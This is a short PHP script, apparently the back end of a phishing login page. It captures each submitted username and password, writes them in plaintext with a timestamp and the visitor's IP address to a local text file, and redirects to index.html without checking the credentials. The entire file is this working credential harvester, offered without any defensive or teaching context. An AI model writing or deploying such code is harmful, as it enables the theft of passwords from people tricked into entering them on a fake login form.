<?php
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    // Get the form data
    $username = $_POST['username'];
    $password = $_POST['password'];
    
    // Get the current date and time
    $timestamp = date('Y-m-d H:i:s');
    
    // Get the user's IP address
    $ip_address = $_SERVER['REMOTE_ADDR'];
    
    // Prepare the data to be saved
    $data = "Time: $timestamp | IP: $ip_address | Username: $username | Password: $password\n";
    
    // Save to a text file
    $file = 'login_attempts.txt';
    file_put_contents($file, $data, FILE_APPEND | LOCK_EX);
    
    // Redirect back to the login page
    header('Location: index.html');
    exit();
}
?>